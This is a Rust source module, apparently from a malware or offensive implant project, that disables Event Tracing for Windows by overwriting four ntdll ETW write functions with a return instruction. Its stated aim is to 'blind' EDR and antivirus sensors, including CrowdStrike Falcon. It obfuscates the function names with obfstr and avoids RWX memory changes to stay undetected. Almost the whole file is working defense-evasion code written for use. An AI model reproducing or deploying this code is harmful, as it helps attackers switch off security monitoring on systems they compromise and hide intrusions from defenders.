#![cfg(target_os = "windows")]
//! ETW (Event Tracing for Windows) Patching Module
//! 
//! This module disables ETW telemetry to blind EDR/AV sensors.
//! EDRs rely heavily on ETW events for detection - by patching the
//! ETW functions, we prevent telemetry from being generated.
//!
//! # Techniques
//! - Patches `EtwEventWrite` to return early
//! - Patches `EtwEventWriteFull` and `EtwEventWriteEx`
//! - Uses VirtualProtect for memory manipulation
//!
//! # Usage
//! ```rust
//! use crate::stealth::etw_patcher;
//! 
//! // Patch ETW at startup
//! if etw_patcher::patch_etw().is_ok() {
//!     println!("ETW patched - EDR blinded");
//! }
//! ```
//!
//! # Reference
//! Based on techniques from Rust-for-Malware-Development

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]

use log::{info, warn, debug, error};
use std::collections::HashMap;

#[cfg(target_os = "windows")]
use winapi::{
    shared::minwindef::{LPVOID, DWORD, FALSE},
    um::{
        libloaderapi::{GetModuleHandleA, GetProcAddress},
        memoryapi::VirtualProtect,
    },
};

/// ETW Patch status
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum EtwPatchStatus {
    /// Successfully patched
    Patched,
    /// Already patched
    AlreadyPatched,
    /// Failed to patch
    Failed,
    /// Not on Windows
    NotWindows,
}

/// ETW Patcher state
pub struct EtwPatcher {
    /// Whether EtwEventWrite is patched
    pub etw_event_write_patched: bool,
    /// Whether EtwEventWriteFull is patched
    pub etw_event_write_full_patched: bool,
    /// Original bytes per function name for correct restoration
    original_bytes: HashMap<String, Vec<u8>>,
    /// Original memory protection per function for restoration
    original_protection: HashMap<String, u32>,
}

impl Default for EtwPatcher {
    fn default() -> Self {
        Self::new()
    }
}

impl EtwPatcher {
    /// Create new ETW patcher
    pub fn new() -> Self {
        Self {
            etw_event_write_patched: false,
            etw_event_write_full_patched: false,
            original_bytes: HashMap::new(),
            original_protection: HashMap::new(),
        }
    }

    #[cfg(target_os = "windows")]
    pub fn patch_all(&mut self) -> Result<(), String> {
        // BUG E2 FIX: Do NOT log before patching — those log calls emit ETW events
        // that reach CS Falcon BEFORE we've blinded its telemetry channel.
        // All log calls are deferred to AFTER each patch succeeds.

        // BUG E1 FIX: Patch all four ETW write functions.
        // CS Falcon's kernel sensor reads telemetry via EtwEventWriteNoRegistration
        // even when EtwEventWrite is patched — so patching only the primary was
        // leaving a live telemetry channel open.
        //
        // E0716 fix: bind obfstr results to locals so they live through the loop.
        let t1 = obfstr::obfstr!("EtwEventWrite").to_owned();
        let t2 = obfstr::obfstr!("EtwEventWriteFull").to_owned();
        let t3 = obfstr::obfstr!("EtwEventWriteNoRegistration").to_owned();
        let t4 = obfstr::obfstr!("EtwEventWriteEndScenario").to_owned();
        let ntdll = obfstr::obfstr!("ntdll.dll").to_owned();
        let targets = [t1.as_str(), t2.as_str(), t3.as_str(), t4.as_str()];

        for target in &targets {
            match self.patch_function(&ntdll, target) {
                Ok(_) => {
                    // E2: log AFTER the patch is applied (no ETW event leak)
                    if *target == obfstr::obfstr!("EtwEventWrite") {
                        self.etw_event_write_patched = true;
                    } else if *target == obfstr::obfstr!("EtwEventWriteFull") {
                        self.etw_event_write_full_patched = true;
                    }
                    #[cfg(debug_assertions)]
                    log::debug!("[ETW] {} patched", target); // safe: ETW already blind
                }
                Err(e) => {
                    #[cfg(debug_assertions)]
                    log::debug!("[ETW] {} not available: {}", target, e);
                }
            }
        }

        if self.etw_event_write_patched {
            // E2: this log is safe — ETW is already patched at this point
            #[cfg(debug_assertions)]
            log::debug!("[ETW] All ETW telemetry channels blinded");
            Ok(())
        } else {
            Err("Failed to patch primary EtwEventWrite".to_string())
        }
    }

    /// Patch a single function to return immediately
    #[cfg(target_os = "windows")]
    fn patch_function(&mut self, module: &str, function: &str) -> Result<(), String> {
        use std::ffi::CString;

        unsafe {
            // Get module handle
            let module_cstr = CString::new(module).map_err(|e| e.to_string())?;
            let module_handle = GetModuleHandleA(module_cstr.as_ptr());
            
            if module_handle.is_null() {
                return Err(format!("Module {} not found", module));
            }

            // Get function address
            let func_cstr = CString::new(function).map_err(|e| e.to_string())?;
            let func_addr = GetProcAddress(module_handle, func_cstr.as_ptr());
            
            if func_addr.is_null() {
                return Err(format!("Function {} not found", function));
            }

            debug!("[ETW] {} found at {:?}", function, func_addr);

            // Patch byte: ret (0xC3) - makes function return immediately
            let patch: [u8; 1] = [0xC3]; // ret

            // Save original byte keyed by function name (not overwritten by next call)
            let original = *(func_addr as *const u8);
            self.original_bytes.insert(function.to_string(), vec![original]);

            // Step 1: Change to PAGE_READWRITE (NOT RWX  avoids EDR RWX detection)
            let mut old_protect: DWORD = 0;
            let result = VirtualProtect(
                func_addr as LPVOID,
                patch.len(),
                0x04, // PAGE_READWRITE
                &mut old_protect,
            );

            if result == FALSE {
                return Err("VirtualProtect failed".to_string());
            }

            // Save original protection
            self.original_protection.insert(function.to_string(), old_protect);

            // Write patch
            std::ptr::copy_nonoverlapping(
                patch.as_ptr(),
                func_addr as *mut u8,
                patch.len(),
            );

            // Step 2: Restore original protection
            let mut temp: DWORD = 0;
            VirtualProtect(
                func_addr as LPVOID,
                patch.len(),
                old_protect,
                &mut temp,
            );

            Ok(())
        }
    }

    /// Check if ETW is patched
    pub fn is_patched(&self) -> bool {
        self.etw_event_write_patched
    }

    #[cfg(not(target_os = "windows"))]
    pub fn patch_all(&mut self) -> Result<(), String> {
        debug!("[ETW] Not on Windows - ETW patching not applicable");
        Ok(())
    }
}

/// Global ETW patcher instance (thread-safe via Mutex)
static ETW_PATCHER: std::sync::Mutex<Option<EtwPatcher>> = std::sync::Mutex::new(None);

/// Initialize and patch ETW (call once at startup)
#[cfg(target_os = "windows")]
pub fn patch_etw() -> Result<EtwPatchStatus, String> {
    // Recover from a poisoned mutex (previous unsafe panic) instead of propagating error
    let mut guard = ETW_PATCHER.lock()
        .unwrap_or_else(|poisoned| {
            log::warn!("[ETW] Mutex was poisoned by previous panic — recovering");
            poisoned.into_inner()
        });

    if let Some(ref patcher) = *guard {
        if patcher.is_patched() {
            return Ok(EtwPatchStatus::AlreadyPatched);
        }
    }

    let mut patcher = EtwPatcher::new();
    match patcher.patch_all() {
        Ok(_) => {
            let status = if patcher.is_patched() {
                EtwPatchStatus::Patched
            } else {
                EtwPatchStatus::Failed
            };
            *guard = Some(patcher);
            Ok(status)
        }
        Err(e) => {
            *guard = Some(patcher);
            Err(e)
        }
    }
}

#[cfg(not(target_os = "windows"))]
pub fn patch_etw() -> Result<EtwPatchStatus, String> {
    Ok(EtwPatchStatus::NotWindows)
}

/// Check if ETW is currently patched
pub fn is_etw_patched() -> bool {
    ETW_PATCHER.lock().map_or(false, |g| g.as_ref().map_or(false, |p| p.is_patched()))
}

/// Initialize ETW patching module
pub fn init() -> bool {
    match patch_etw() {
        Ok(EtwPatchStatus::Patched) => {
            #[cfg(debug_assertions)]
            log::debug!("[ETW] ETW telemetry disabled");
            true
        }
        Ok(EtwPatchStatus::AlreadyPatched) => {
            log::debug!("[ETW] Already patched");
            true
        }
        Ok(EtwPatchStatus::NotWindows) => {
            log::debug!("[ETW] Not on Windows");
            true
        }
        Ok(EtwPatchStatus::Failed) | Err(_) => {
            log::warn!("[STEALTH] Phase 4 patch failed (non-critical)");
            false
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_etw_patcher_creation() {
        let patcher = EtwPatcher::new();
        assert!(!patcher.is_patched());
    }
}
